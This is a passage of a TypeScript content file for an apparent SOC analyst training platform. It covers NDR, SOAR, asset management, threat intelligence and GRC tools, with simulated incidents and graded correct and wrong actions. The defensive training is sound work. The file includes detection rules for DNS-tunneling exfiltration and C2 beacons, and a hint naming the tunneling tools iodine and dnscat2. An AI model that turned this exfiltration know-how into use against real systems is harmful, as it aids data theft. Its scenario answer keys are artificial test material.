        { time: '11:05:00', event: '250+ unique subdomain queries in 5 minutes — encoding pattern detected', source: 'NDR Anomaly Detection' },
        { time: '11:06:00', event: 'Decoded payload contains: employee names, email addresses, salary data', source: 'NDR Deep Inspection' },
        { time: '11:07:00', event: 'Cross-reference: WORKSTATION-089 user accessed HR share 30 min prior', source: 'SIEM Correlation' }
      ],
      investigationSteps: [
        { step: 1, action: 'Analyze DNS query patterns', tool: 'NDR DNS Dashboard', expected: 'Long subdomain names with Base64-like characters = DNS tunneling', hint: 'Normal DNS queries are short; tunneling queries are 50+ characters' },
        { step: 2, action: 'Decode the data being exfiltrated', tool: 'NDR Packet Capture', expected: 'Base64 decode reveals structured PII data', hint: 'Use CyberChef to decode Base64 subdomains' },
        { step: 3, action: 'Identify the exfiltration tool', tool: 'EDR + NDR', expected: 'Check what process is generating DNS queries on endpoint', hint: 'Could be iodine, dnscat2, or custom tool' },
        { step: 4, action: 'Assess data scope', tool: 'SIEM + File Audit', expected: 'Correlate with file access logs to determine what was stolen', hint: 'Check HR share access logs for the user' },
        { step: 5, action: 'Contain the exfiltration channel', tool: 'DNS + Firewall', expected: 'Sinkhole the domain, block at DNS resolver, isolate endpoint', hint: 'Block the domain at internal DNS — not just firewall' }
      ],
      iocs: [
        { type: 'Domain', value: 'data-sync-service.xyz', context: 'DNS tunneling C2/exfiltration domain' },
        { type: 'Pattern', value: 'Base64-encoded DNS subdomains > 50 chars', context: 'DNS tunneling indicator' },
        { type: 'Volume', value: '250+ unique DNS queries in 5 min', context: 'Abnormal DNS query volume' },
        { type: 'Data', value: 'Employee PII (names, emails, salary)', context: 'Exfiltrated sensitive data' }
      ],
      correctAction: 'Sinkhole domain at internal DNS resolvers, block at firewall, isolate WORKSTATION-089, identify exfiltration tool, assess total data loss, engage Legal for DPDP notification, file CERT-In report.',
      wrongActions: [
        'Only blocking the domain without isolating the endpoint',
        'Not decoding the DNS queries to assess data loss scope',
        'Ignoring the file access correlation (missing the full picture)',
        'Not checking other endpoints for similar DNS patterns'
      ],
      businessImpact: 'Employee PII (salary, personal data) exfiltrated via DNS. DPDP Act notification required. DNS tunneling bypassed all firewall rules — indicates gap in egress controls.',
      frameworks: ['NIST CSF DE.CM-1', 'ISO 27001 A.13.1.1', 'MITRE ATT&CK T1048.003', 'CERT-In Reporting'],
      certAlignment: ['CompTIA Security+ Domain 3', 'CEH Module 12', 'CySA+ Domain 3']
    }
  ],
  progression: [
    { level: 'learn', label: 'LEARN', description: 'Understand network monitoring, protocols, and baseline behavior', tasks: ['Study network protocol analysis fundamentals', 'Learn DNS/HTTP/HTTPS traffic patterns', 'Understand behavioral baselining', 'Review C2 communication patterns'], unlockCriteria: 'Complete reading tasks' },
    { level: 'do', label: 'DO', description: 'Follow guided network investigation', tasks: ['Analyze pre-loaded DNS tunneling alert', 'Identify C2 beacon patterns in traffic', 'Correlate network and endpoint data', 'Practice traffic replay analysis'], unlockCriteria: 'Complete guided investigation' },
    { level: 'practise', label: 'PRACTISE', description: 'Investigate network anomalies independently', tasks: ['Detect lateral movement via SMB analysis', 'Identify encrypted C2 via JA3 fingerprinting', 'Analyze traffic spike for exfiltration', 'Write network detection signature'], unlockCriteria: 'Detect 3 network-based threats' },
    { level: 'implement', label: 'IMPLEMENT', description: 'Build network detection rules', tasks: ['Create DNS tunneling detection rule', 'Build C2 beacon pattern detector', 'Design network segmentation monitoring', 'Implement traffic baseline thresholds'], unlockCriteria: 'Deploy 1 network detection rule' },
    { level: 'excel', label: 'EXCEL', description: 'Handle encrypted/obfuscated network attacks', tasks: ['Detect C2 over HTTPS using metadata analysis', 'Investigate protocol abuse (DNS over HTTPS)', 'Analyze multi-hop proxy chains', 'Produce network forensic report'], unlockCriteria: 'Score 90%+ on advanced scenario' }
  ],
  frameworks: [
    { name: 'NIST CSF', controls: ['DE.CM-1 (Network Monitoring)', 'DE.AE-1 (Baseline Established)'], relevance: 'NDR is primary network monitoring implementation' },
    { name: 'ISO 27001', controls: ['A.13.1.1 (Network Controls)', 'A.13.1.2 (Network Services)'], relevance: 'Network monitoring is mandatory control' },
    { name: 'MITRE ATT&CK', controls: ['Lateral Movement', 'Command and Control', 'Exfiltration'], relevance: 'NDR detects network-based attack phases' }
  ],
  certifications: [
    { name: 'CompTIA Security+', examCode: 'SY0-701', domains: ['Domain 3: Security Architecture'] },
    { name: 'CEH', examCode: 'v12', domains: ['Module 12: Sniffing'] },
    { name: 'CySA+', examCode: 'CS0-003', domains: ['Domain 3: Security Operations'] }
  ],
  asciiVisual: `
┌─────────────────────────────────────────────────────┐
│           NETWORK TRAFFIC ANALYSIS                   │
├─────────────────────────────────────────────────────┤
│                                                      │
│  [Internet] ←──→ [Firewall] ←──→ [DMZ]             │
│                      │                               │
│                 [NDR Sensor]                          │
│                      │                               │
│            ┌─────────┴─────────┐                     │
│            │   Core Switch     │                     │
│            │   [SPAN Port]     │                     │
│            └─┬───┬───┬───┬────┘                     │
│              │   │   │   │                           │
│           Servers Users  IoT  Cloud                   │
│                                                      │
│  Traffic Baseline:                                   │
│  ━━━━━━━━━━━━━━━━━━━━━  Normal (80%)                │
│  ▓▓▓▓▓▓▓▓             Anomalous (15%)               │
│  ████                  Malicious (5%)                │
└─────────────────────────────────────────────────────┘`,
  keyMetrics: [
    { name: 'Traffic Analyzed', value: '12.4 Gbps', target: '< 20 Gbps', status: 'good' },
    { name: 'Anomalies Detected', value: '34', target: 'N/A', status: 'warning' },
    { name: 'C2 Candidates', value: '2', target: '0', status: 'critical' },
    { name: 'Lateral Movement Alerts', value: '5', target: '< 3', status: 'warning' },
    { name: 'DNS Queries/sec', value: '2,100', target: '< 5,000', status: 'good' },
    { name: 'Encrypted Traffic', value: '78%', target: 'N/A', status: 'good' }
  ],
  correlationRules: [
    { name: 'DNS Tunneling', logic: 'IF dns_query_length > 50 AND unique_subdomains > 100 WITHIN 5min THEN alert CRITICAL', severity: 'critical' },
    { name: 'C2 Beacon', logic: 'IF outbound_interval_consistent AND dest_new_domain AND volume_low THEN alert HIGH', severity: 'high' },
    { name: 'SMB Lateral Movement', logic: 'IF SMB connections to 3+ unique hosts WITHIN 10min THEN alert CRITICAL', severity: 'critical' }
  ]
};

// ============================================================================
// SOAR CONTENT
// ============================================================================
const soarContent: SOCToolContent = {
  toolId: 'soar',
  fiveW1H: {
    what: 'Security Orchestration, Automation, and Response — platform that automates repetitive SOC workflows, orchestrates multi-tool responses, and manages incident cases from detection to resolution. Connects SIEM, EDR, NDR, firewall, email gateway, and ticketing systems into unified playbooks.',
    why: 'A SOC analyst manually triaging an alert takes 15-30 minutes: check SIEM → check EDR → check threat intel → check IAM → decide → contain → document. SOAR automates the first 5 steps in seconds, reducing MTTR by 70%. At 500+ alerts/day, manual triage is impossible. SOAR ensures consistency — every alert follows the same process.',
    who: 'SOC L1: Execute automated playbooks, handle escalated exceptions. SOC L2: Design and tune playbooks, create new automation workflows. SOC Manager: Monitor automation metrics, approve playbook changes. Security Engineer: API integrations, custom actions.',
    when: 'Automated: SIEM offense → SOAR playbook triggers within 30 seconds. Semi-automated: Playbook enriches, presents decision to analyst, waits for input. Scheduled: Daily/weekly automated reports, IOC sweeps, compliance checks. On-demand: Manual playbook execution for ad-hoc tasks.',
    where: 'Cloud-hosted or on-premises. Integrates with: SIEM (offense ingestion), EDR (containment actions), Firewall (block rules), Email Gateway (quarantine), IAM (account disable), Ticketing (case creation), Threat Intel (IOC enrichment).',
    how: 'Trigger (SIEM offense / manual) → Playbook Selection → Automated Enrichment (threat intel, asset context, IAM lookup) → Decision Point (auto-resolve or analyst input) → Response Action (contain, block, isolate) → Documentation (case notes, timeline) → Metrics Update → Close or Escalate.'
  },
  incidents: [
    {
      id: 'SOAR-INC-001',
      title: 'Automated Phishing Response Playbook Execution',
      severity: 'high',
      category: 'Phishing Response',
      mitreTactic: 'Initial Access',
      mitreId: 'T1566.001',
      description: 'SOAR playbook automatically triggered when SIEM detected phishing campaign. Demonstrates automated enrichment, containment, and communication workflow.',
      timeline: [
        { time: '10:00:00', event: 'SIEM offense: Phishing campaign detected (12 emails)', source: 'SIEM → SOAR Trigger' },
        { time: '10:00:05', event: 'SOAR Playbook "Phishing-Response-v3" initiated', source: 'SOAR Engine' },
        { time: '10:00:10', event: 'Auto-enrichment: Sender domain WHOIS (registered 1 day ago)', source: 'SOAR → Threat Intel API' },
        { time: '10:00:15', event: 'Auto-enrichment: URL reputation check (malicious)', source: 'SOAR → VirusTotal API' },
        { time: '10:00:20', event: 'Auto-enrichment: Attachment hash check (known malware)', source: 'SOAR → Malware DB' },
        { time: '10:00:30', event: 'DECISION POINT: Auto-quarantine or escalate to analyst?', source: 'SOAR Decision Node' },
        { time: '10:00:35', event: 'Auto-quarantine: Removed emails from all 12 mailboxes', source: 'SOAR → Email Gateway API' },
        { time: '10:00:40', event: 'Auto-block: Sender domain blocked at email gateway', source: 'SOAR → Email Policy' },
        { time: '10:00:45', event: 'Check: Did any user click the URL? → 1 user clicked', source: 'SOAR → Proxy Logs' },
        { time: '10:01:00', event: 'ESCALATION: User clicked — EDR scan initiated on endpoint', source: 'SOAR → EDR API' },
        { time: '10:01:30', event: 'Case created in ticketing system with full timeline', source: 'SOAR → ServiceNow' }
      ],
      investigationSteps: [
        { step: 1, action: 'Review SOAR playbook execution log', tool: 'SOAR Dashboard', expected: 'Verify all automated steps completed successfully', hint: 'Check for any failed API calls or timeouts' },
        { step: 2, action: 'Validate auto-enrichment results', tool: 'SOAR Enrichment Panel', expected: 'Confirm domain reputation, URL analysis, hash results', hint: 'Cross-reference with manual threat intel check' },
        { step: 3, action: 'Verify email quarantine scope', tool: 'Email Gateway', expected: 'All 12 emails removed from all mailboxes', hint: 'Check for any emails that were already forwarded' },
        { step: 4, action: 'Handle the escalated click case', tool: 'EDR + SOAR', expected: 'Investigate the user who clicked — check for malware execution', hint: 'This is where human judgment is needed — SOAR escalated correctly' },
        { step: 5, action: 'Close the case with documentation', tool: 'SOAR Case Management', expected: 'Complete incident report with timeline, actions, and lessons learned', hint: 'Include metrics: Time to Detect, Time to Contain, Time to Resolve' }
      ],
      iocs: [
        { type: 'Automation', value: 'Playbook executed in 90 seconds', context: 'Manual process would take 25-30 minutes' },
        { type: 'Integration', value: '5 tools orchestrated', context: 'SIEM, Threat Intel, Email, EDR, Ticketing' },
        { type: 'Decision', value: 'Auto-quarantine + escalation for click', context: 'Correct split — routine action automated, exception escalated' }
      ],
      correctAction: 'Review automated actions, handle the escalated user click case manually, verify no other users interacted with the phishing content, update playbook if needed, close case with full documentation.',
      wrongActions: [
        'Overriding SOAR automation without reviewing the results first',
        'Closing the case without investigating the user who clicked',
        'Not checking if the playbook missed any steps',
        'Not updating the playbook with lessons learned'
      ],
      businessImpact: 'Phishing campaign contained in 90 seconds vs 25-30 minutes manually. 11 of 12 users protected before they could interact with malicious content. One user click escalated for investigation.',
      frameworks: ['NIST CSF RS.RP-1', 'ISO 27001 A.16.1.5', 'SOAR Best Practices', 'MITRE ATT&CK T1566.001'],
      certAlignment: ['CompTIA Security+ Domain 4', 'SC-200 Module 4', 'CISSP Domain 7']
    }
  ],
  progression: [
    { level: 'learn', label: 'LEARN', description: 'Understand SOAR architecture, playbook design, and API orchestration', tasks: ['Study SOAR workflow concepts', 'Learn playbook trigger types', 'Understand API integration patterns', 'Review common automation use cases'], unlockCriteria: 'Complete reading tasks' },
    { level: 'do', label: 'DO', description: 'Follow guided playbook execution', tasks: ['Execute pre-built phishing response playbook', 'Review automated enrichment results', 'Handle decision point in guided mode', 'Close case with documentation'], unlockCriteria: 'Complete guided playbook execution' },
    { level: 'practise', label: 'PRACTISE', description: 'Manage SOAR workflows independently', tasks: ['Execute 3 different playbooks for various alert types', 'Handle playbook failures and fallback actions', 'Customize enrichment sources', 'Design case management workflow'], unlockCriteria: 'Successfully execute 3 playbooks' },
    { level: 'implement', label: 'IMPLEMENT', description: 'Build custom playbooks', tasks: ['Design new playbook for insider threat detection', 'Create multi-tool orchestration workflow', 'Build automated compliance reporting playbook', 'Implement SLA monitoring automation'], unlockCriteria: 'Deploy 1 custom playbook' },
    { level: 'excel', label: 'EXCEL', description: 'Optimize SOC automation strategy', tasks: ['Handle playbook cascade failures under pressure', 'Design exception handling for edge cases', 'Build metrics dashboard for automation ROI', 'Produce automation strategy for CISO'], unlockCriteria: 'Score 90%+ on automation scenario' }
  ],
  frameworks: [
    { name: 'NIST CSF', controls: ['RS.RP-1 (Response Planning)', 'RS.CO-1 (Response Communications)'], relevance: 'SOAR automates response planning and execution' },
    { name: 'ISO 27001', controls: ['A.16.1.5 (Response to Incidents)', 'A.16.1.6 (Learning from Incidents)'], relevance: 'Playbooks implement standardized incident response' }
  ],
  certifications: [
    { name: 'CompTIA Security+', examCode: 'SY0-701', domains: ['Domain 4: Security Operations'] },
    { name: 'SC-200', examCode: 'Microsoft Security Operations', domains: ['Module 4: Microsoft Sentinel SOAR'] },
    { name: 'CISSP', examCode: '(ISC)²', domains: ['Domain 7: Security Operations'] }
  ],
  asciiVisual: `
┌─────────────────────────────────────────────────────┐
│              SOAR PLAYBOOK FLOW                      │
├─────────────────────────────────────────────────────┤
│                                                      │
│  [SIEM Offense] ──→ [TRIGGER]                       │
│                        │                             │
│                   ┌────▼────┐                        │
│                   │ ENRICH  │ ← Threat Intel API     │
│                   │         │ ← Asset Context         │
│                   │         │ ← IAM Lookup            │
│                   └────┬────┘                        │
│                        │                             │
│                   ┌────▼────┐                        │
│                   │ DECIDE  │ Auto or Analyst?        │
│                   └──┬───┬──┘                        │
│                 Auto │   │ Escalate                   │
│               ┌──────▼┐ ┌▼───────┐                   │
│               │CONTAIN│ │ANALYST │                   │
│               │ Block │ │ Review │                   │
│               │Isolate│ │ Decide │                   │
│               └──┬────┘ └───┬────┘                   │
│                  │          │                         │
│               ┌──▼──────────▼──┐                     │
│               │   DOCUMENT     │                     │
│               │ Case + Metrics │                     │
│               └────────────────┘                     │
└─────────────────────────────────────────────────────┘`,
  keyMetrics: [
    { name: 'Playbooks Active', value: '24', target: 'N/A', status: 'good' },
    { name: 'Auto-Resolved', value: '67%', target: '> 60%', status: 'good' },
    { name: 'Avg Playbook Time', value: '42s', target: '< 60s', status: 'good' },
    { name: 'Failed Executions', value: '3', target: '0', status: 'warning' },
    { name: 'API Health', value: '98.7%', target: '> 99%', status: 'warning' },
    { name: 'MTTR Improvement', value: '73%', target: '> 50%', status: 'good' }
  ],
  correlationRules: [
    { name: 'Playbook Trigger', logic: 'IF siem_offense AND severity >= HIGH THEN execute playbook_auto', severity: 'high' },
    { name: 'Escalation Rule', logic: 'IF enrichment_score >= 80 OR user_clicked THEN escalate_to_analyst', severity: 'high' },
    { name: 'Auto-Resolve', logic: 'IF known_false_positive AND enrichment_clean THEN auto_close', severity: 'low' }
  ]
};

// ============================================================================
// REMAINING TOOLS (Asset Mgmt, Threat Intel, GRC)
// ============================================================================
const assetContent: SOCToolContent = {
  toolId: 'asset_mgmt',
  fiveW1H: {
    what: 'Asset and Risk Management — centralized inventory of all hardware, software, users, and data assets across the enterprise with criticality scoring, vulnerability mapping, and business impact classification. The foundation of every security decision.',
    why: 'You cannot protect what you do not know exists. When a SIEM alert fires on IP 10.10.5.42, you need to know: Is this a Domain Controller or a test VM? Who owns it? What data does it hold? What business process depends on it? Asset management answers these questions in seconds, enabling risk-based triage.',
    who: 'SOC Analyst: Context for alert triage (asset criticality determines priority). IT Operations: Asset lifecycle management. Risk Manager: Risk assessment based on asset value. Compliance Officer: Audit scope and evidence.',
    when: 'Continuous: Auto-discovery scans every 4 hours. Real-time: Asset context enrichment during alert triage. Scheduled: Monthly vulnerability scans, quarterly risk assessments. Triggered: New asset onboarding, decommissioning.',
    where: 'CMDB (Configuration Management Database) integrated with: SIEM (asset enrichment), EDR (agent deployment tracking), Vulnerability Scanner (scan results), IAM (user-to-device mapping), Network (DHCP/DNS discovery).',
    how: 'Auto-Discovery (network scan) → Classification (server/workstation/IoT) → Criticality Scoring (BIA) → Vulnerability Mapping → Risk Score Calculation → Owner Assignment → Lifecycle Tracking → Compliance Evidence.'
  },
  incidents: [],
  progression: [
    { level: 'learn', label: 'LEARN', description: 'Understand asset classification and criticality scoring', tasks: ['Study CMDB structure and asset types', 'Learn BIA (Business Impact Analysis)', 'Understand vulnerability-to-asset mapping', 'Review asset lifecycle management'], unlockCriteria: 'Complete reading' },
    { level: 'do', label: 'DO', description: 'Navigate asset inventory and add context to alerts', tasks: ['Look up assets by IP during alert triage', 'Review asset criticality scores', 'Check vulnerability status of affected assets', 'Map asset to business process'], unlockCriteria: 'Complete guided tasks' },
    { level: 'practise', label: 'PRACTISE', description: 'Perform asset-based risk assessment', tasks: ['Calculate risk scores for asset groups', 'Prioritize patching based on asset criticality', 'Create asset change management report', 'Audit asset inventory accuracy'], unlockCriteria: 'Complete 3 risk assessments' },
    { level: 'implement', label: 'IMPLEMENT', description: 'Design asset management workflows', tasks: ['Create auto-discovery configuration', 'Build criticality scoring model', 'Design decommissioning workflow', 'Implement asset-to-SIEM enrichment'], unlockCriteria: 'Deploy 1 workflow' },
    { level: 'excel', label: 'EXCEL', description: 'Strategic asset risk management', tasks: ['Present risk posture to executive leadership', 'Design asset risk reduction roadmap', 'Optimize vulnerability management program', 'Produce compliance evidence package'], unlockCriteria: 'Score 90%+' }
  ],
  frameworks: [
    { name: 'NIST CSF', controls: ['ID.AM-1 (Physical Devices)', 'ID.AM-2 (Software Platforms)', 'ID.AM-5 (Resources Prioritized)'], relevance: 'Asset inventory is the foundation of the Identify function' },
    { name: 'ISO 27001', controls: ['A.8.1.1 (Asset Inventory)', 'A.8.1.2 (Asset Ownership)'], relevance: 'Mandatory control for information asset management' },
    { name: 'CIS Controls', controls: ['Control 1 (Hardware Inventory)', 'Control 2 (Software Inventory)'], relevance: 'First two CIS controls — foundational' }
  ],
  certifications: [
    { name: 'CompTIA Security+', examCode: 'SY0-701', domains: ['Domain 1: General Security Concepts'] },
    { name: 'CISSP', examCode: '(ISC)²', domains: ['Domain 2: Asset Security'] }
  ],
  asciiVisual: `
┌─────────────────────────────────────────────────────┐
│              ASSET INVENTORY                         │
├────────────┬──────────┬──────────┬───────────────────┤
│ Asset      │ Type     │Critical  │ Vuln Status       │
├────────────┼──────────┼──────────┼───────────────────┤
│ DC01       │ Server   │ ★★★★★   │ 2 Critical        │
│ DC02       │ Server   │ ★★★★★   │ 1 High            │
│ WEB01      │ Server   │ ★★★★    │ 5 Medium          │
│ DB01       │ Database │ ★★★★★   │ 0 (Patched)       │
│ FW-EDGE-01 │ Firewall │ ★★★★★   │ 1 Critical        │
│ WKS-*      │ Desktop  │ ★★      │ 47 Mixed          │
│ PRINTER-*  │ IoT      │ ★       │ Not Scanned       │
├────────────┴──────────┴──────────┴───────────────────┤
│ Total: 2,547 assets | 47 critical | 12 unmanaged    │
└─────────────────────────────────────────────────────┘`,
  keyMetrics: [
    { name: 'Total Assets', value: '2,547', target: 'N/A', status: 'good' },
    { name: 'Agent Coverage', value: '97%', target: '> 99%', status: 'warning' },
    { name: 'Critical Assets', value: '47', target: 'N/A', status: 'good' },
    { name: 'Unmanaged Assets', value: '12', target: '0', status: 'critical' },
    { name: 'Avg Vuln Age', value: '18 days', target: '< 30 days', status: 'good' },
    { name: 'Patch Compliance', value: '89%', target: '> 95%', status: 'warning' }
  ],
  correlationRules: []
};

const threatIntelContent: SOCToolContent = {
  toolId: 'threat_intel',
  fiveW1H: {
    what: 'Threat Intelligence Platform — aggregates, normalizes, and distributes Indicators of Compromise (IOCs), threat actor profiles, TTPs (Tactics, Techniques, Procedures), and vulnerability intelligence from multiple feeds. Enriches SOC alerts with contextual threat data.',
    why: 'An IP address alone means nothing. Is it a Tor exit node? Is it associated with APT28? Was it used in a campaign targeting financial services last week? Threat intelligence transforms raw data into actionable context. It reduces false positive rates by 30-40% and enables proactive threat hunting.',
    who: 'SOC L1: IOC lookup during alert triage. SOC L2: Threat actor profiling, TTP analysis. Threat Hunter: Proactive hunting based on intelligence reports. CTI Analyst: Feed management, report creation.',
    when: 'Real-time: Automatic alert enrichment via SIEM/SOAR integration. Daily: Feed ingestion and IOC database updates. Weekly: Threat landscape briefings. Ad-hoc: Manual IOC lookups during investigations.',
    where: 'Centralized TIP (Threat Intelligence Platform) with feeds from: Open-source (OTX, Abuse.ch, MISP), Commercial (CrowdStrike, Recorded Future), Government (CERT-In advisories, CISA), Internal (past incident IOCs).',
    how: 'Feed Ingestion → Normalization (STIX/TAXII) → Deduplication → Scoring → Distribution to SIEM/EDR/Firewall → Alert Enrichment → Analyst Context → Threat Hunting Queries → Reporting.'
  },
  incidents: [],
  progression: [
    { level: 'learn', label: 'LEARN', description: 'Understand threat intelligence lifecycle and IOC types', tasks: ['Study IOC types (IP, domain, hash, URL, email)', 'Learn STIX/TAXII standards', 'Understand threat actor profiling', 'Review MITRE ATT&CK framework'], unlockCriteria: 'Complete reading' },
    { level: 'do', label: 'DO', description: 'Perform IOC lookups and enrichment', tasks: ['Look up suspicious IP in threat intel feeds', 'Check file hash against malware databases', 'Review threat actor profile', 'Map IOC to MITRE ATT&CK technique'], unlockCriteria: 'Complete guided lookups' },
    { level: 'practise', label: 'PRACTISE', description: 'Use threat intel for proactive hunting', tasks: ['Create threat hunting hypothesis from intel report', 'Search SIEM for IOCs from latest threat briefing', 'Analyze campaign targeting your industry sector', 'Write threat intelligence brief'], unlockCriteria: 'Complete 3 hunting exercises' },
    { level: 'implement', label: 'IMPLEMENT', description: 'Build threat intelligence workflows', tasks: ['Configure automated IOC feed ingestion', 'Create SIEM enrichment rule using TI data', 'Design threat intelligence sharing workflow', 'Build sector-specific threat dashboard'], unlockCriteria: 'Deploy 1 TI workflow' },
    { level: 'excel', label: 'EXCEL', description: 'Strategic threat intelligence operations', tasks: ['Produce strategic threat landscape report', 'Design TI-driven detection engineering', 'Create executive threat briefing', 'Develop TI maturity roadmap'], unlockCriteria: 'Score 90%+' }
  ],
  frameworks: [
    { name: 'MITRE ATT&CK', controls: ['All Tactics & Techniques', 'Threat Actor Profiles', 'Campaign Tracking'], relevance: 'Primary framework for TTP classification' },
    { name: 'NIST CSF', controls: ['DE.AE-2 (Analyzed Events)', 'ID.RA-2 (Threat Intelligence)'], relevance: 'Threat intel feeds the Identify and Detect functions' }
  ],
  certifications: [
    { name: 'CompTIA Security+', examCode: 'SY0-701', domains: ['Domain 1: Threats, Attacks, Vulnerabilities'] },
    { name: 'CEH', examCode: 'v12', domains: ['Module 2: Footprinting & Reconnaissance'] },
    { name: 'CySA+', examCode: 'CS0-003', domains: ['Domain 1: Threat & Vulnerability Management'] }
  ],
  asciiVisual: `
┌─────────────────────────────────────────────────────┐
│          THREAT INTELLIGENCE FEEDS                   │
├─────────────────────────────────────────────────────┤
│                                                      │
│  ┌─────────┐  ┌──────────┐  ┌──────────┐            │
│  │ Open    │  │Commercial│  │Government│            │
│  │ Source  │  │  Feeds   │  │  (CERT)  │            │
│  └────┬────┘  └────┬─────┘  └────┬─────┘            │
│       └────────────┼─────────────┘                   │
│                    ▼                                 │
│         ┌──────────────────┐                         │
│         │  TIP (Normalize) │                         │
│         │  STIX/TAXII      │                         │
│         └────────┬─────────┘                         │
│                  │                                   │
│       ┌──────────┼──────────┐                        │
│       ▼          ▼          ▼                        │
│   ┌──────┐  ┌──────┐  ┌──────┐                      │
│   │ SIEM │  │ EDR  │  │  FW  │                      │
│   │Enrich│  │Block │  │Block │                      │
│   └──────┘  └──────┘  └──────┘                      │
│                                                      │
│  Active IOCs: 45,231                                 │
│  Feeds: 8 sources | Updated: 15 min ago             │
└─────────────────────────────────────────────────────┘`,
  keyMetrics: [
    { name: 'Active IOCs', value: '45,231', target: 'N/A', status: 'good' },
    { name: 'Feeds Active', value: '8/8', target: '8/8', status: 'good' },
    { name: 'IOC Matches Today', value: '23', target: 'N/A', status: 'warning' },
    { name: 'Feed Freshness', value: '15 min', target: '< 30 min', status: 'good' },
    { name: 'FP Reduction', value: '34%', target: '> 30%', status: 'good' },
    { name: 'Hunting Queries', value: '12', target: 'N/A', status: 'good' }
  ],
  correlationRules: []
};

const complianceContent: SOCToolContent = {
  toolId: 'compliance',
  fiveW1H: {
    what: 'GRC (Governance, Risk, and Compliance) Engine — unified platform tracking regulatory obligations, compliance controls, risk assessments, audit findings, and evidence collection across CERT-In, DPDP Act 2023, ISO 27001, PCI DSS, NIST CSF, and MITRE ATT&CK frameworks.',
    why: 'Security without compliance is incomplete. When a data breach occurs, the technical response is only half the battle. DPDP Act requires notification within 72 hours. CERT-In mandates reporting within 6 hours. PCI DSS requires specific evidence preservation. GRC ensures these obligations are met, preventing regulatory fines that can reach ₹250 Crore under DPDP Act.',
    who: 'GRC Officer: Control management, audit coordination. SOC Analyst: Evidence collection during incidents. Legal: Regulatory notification coordination. CISO: Risk acceptance decisions, board reporting. Auditor: Control assessment, evidence review.',
    when: 'Continuous: Compliance monitoring and control status tracking. Incident-triggered: Regulatory notification timers start immediately. Scheduled: Quarterly risk assessments, annual audits. Ad-hoc: Board reporting, regulatory inquiries.',
    where: 'GRC platform integrated with: SIEM (incident evidence), IAM (access reviews), Asset CMDB (scope), Ticketing (remediation tracking), Document Management (policies, procedures).',
    how: 'Framework Selection → Control Mapping → Current State Assessment → Gap Analysis → Remediation Planning → Evidence Collection → Continuous Monitoring → Audit Readiness → Reporting → Improvement Cycle.'
  },
  incidents: [],
  progression: [
    { level: 'learn', label: 'LEARN', description: 'Understand regulatory frameworks and compliance obligations', tasks: ['Study CERT-In mandatory reporting requirements', 'Learn DPDP Act 2023 obligations', 'Understand ISO 27001 Annex A controls', 'Review PCI DSS requirements'], unlockCriteria: 'Complete reading' },
    { level: 'do', label: 'DO', description: 'Navigate compliance dashboards and collect evidence', tasks: ['Review compliance control status dashboard', 'Collect evidence for a specific control', 'Start a CERT-In 6-hour notification timer', 'Map an incident to affected frameworks'], unlockCriteria: 'Complete guided tasks' },
    { level: 'practise', label: 'PRACTISE', description: 'Perform compliance activities independently', tasks: ['Conduct gap analysis for ISO 27001 section', 'Prepare DPDP breach notification document', 'Execute compliance evidence collection workflow', 'Create risk assessment report'], unlockCriteria: 'Complete 3 compliance tasks' },
    { level: 'implement', label: 'IMPLEMENT', description: 'Build compliance monitoring workflows', tasks: ['Design automated compliance evidence collection', 'Create regulatory notification playbook', 'Build compliance dashboard for CISO', 'Implement continuous control monitoring'], unlockCriteria: 'Deploy 1 compliance workflow' },
    { level: 'excel', label: 'EXCEL', description: 'Strategic compliance and risk management', tasks: ['Handle multi-framework audit under time pressure', 'Produce board-ready risk report', 'Design compliance automation strategy', 'Navigate regulatory inquiry simulation'], unlockCriteria: 'Score 90%+' }
  ],
  frameworks: [
    { name: 'CERT-In', controls: ['6-hour incident reporting', 'Log retention requirements', 'Incident classification'], relevance: 'Indian regulatory body — mandatory for all organizations' },
    { name: 'DPDP Act 2023', controls: ['Section 8 (Breach Notification)', 'Data Fiduciary obligations', 'Consent management'], relevance: 'Indian data protection law — fines up to ₹250 Crore' },
    { name: 'ISO 27001', controls: ['Annex A (114 controls)', 'Risk Assessment methodology', 'Statement of Applicability'], relevance: 'International standard for information security management' },
    { name: 'PCI DSS', controls: ['12 Requirements', 'Quarterly scans', 'Annual assessment'], relevance: 'Mandatory for organizations handling payment card data' },
    { name: 'NIST CSF', controls: ['Identify, Protect, Detect, Respond, Recover', 'Implementation Tiers', 'Profile creation'], relevance: 'US framework widely adopted globally' }
  ],
  certifications: [
    { name: 'CompTIA Security+', examCode: 'SY0-701', domains: ['Domain 5: Security Program Management'] },
    { name: 'CISSP', examCode: '(ISC)²', domains: ['Domain 1: Security & Risk Management'] },
    { name: 'CISA', examCode: 'ISACA', domains: ['Domain 2: IT Governance & Management'] }
  ],
  asciiVisual: `
┌─────────────────────────────────────────────────────┐
│          COMPLIANCE DASHBOARD                        │
├─────────────────────────────────────────────────────┤
│                                                      │
│  Framework     Status    Controls   Score            │
│  ──────────    ──────    ────────   ─────            │
│  CERT-In       ✅ Active  8/8       100%             │
│  DPDP 2023     ⚠ Partial  12/15     80%             │
│  ISO 27001     ✅ Active  102/114   89%              │
│  PCI DSS       ⚠ Partial  10/12     83%             │
│  NIST CSF      ✅ Active  85/98     87%              │
│  MITRE ATT&CK  ⚠ Gaps    145/201   72%             │
│                                                      │
│  ┌─────────────────────────────────────┐             │
│  │ ⏱ ACTIVE TIMERS                    │             │
│  │ CERT-In Report Due: 4h 23m         │             │
│  │ DPDP Notification: 68h 15m         │             │
│  │ PCI Quarterly Scan: 12 days        │             │
│  └─────────────────────────────────────┘             │
└─────────────────────────────────────────────────────┘`,
  keyMetrics: [
    { name: 'Overall Compliance', value: '87%', target: '> 90%', status: 'warning' },
    { name: 'Open Findings', value: '14', target: '< 10', status: 'warning' },
    { name: 'CERT-In Compliance', value: '100%', target: '100%', status: 'good' },
    { name: 'DPDP Readiness', value: '80%', target: '> 90%', status: 'warning' },
    { name: 'ATT&CK Coverage', value: '72%', target: '> 80%', status: 'critical' },
    { name: 'Audit Findings (Open)', value: '6', target: '0', status: 'warning' }
  ],
  correlationRules: []
};

// ============================================================================
// EXPORT ALL CONTENT
// ============================================================================
export const SOC_TOOL_CONTENT: Record<SOCToolType, SOCToolContent> = {
  siem: siemContent,
  edr: edrContent,
  ndr: ndrContent,
  soar: soarContent,
  asset_mgmt: assetContent,
  threat_intel: threatIntelContent,
  compliance: complianceContent
};

export const getToolContent = (toolId: SOCToolType): SOCToolContent => {
  return SOC_TOOL_CONTENT[toolId];
};
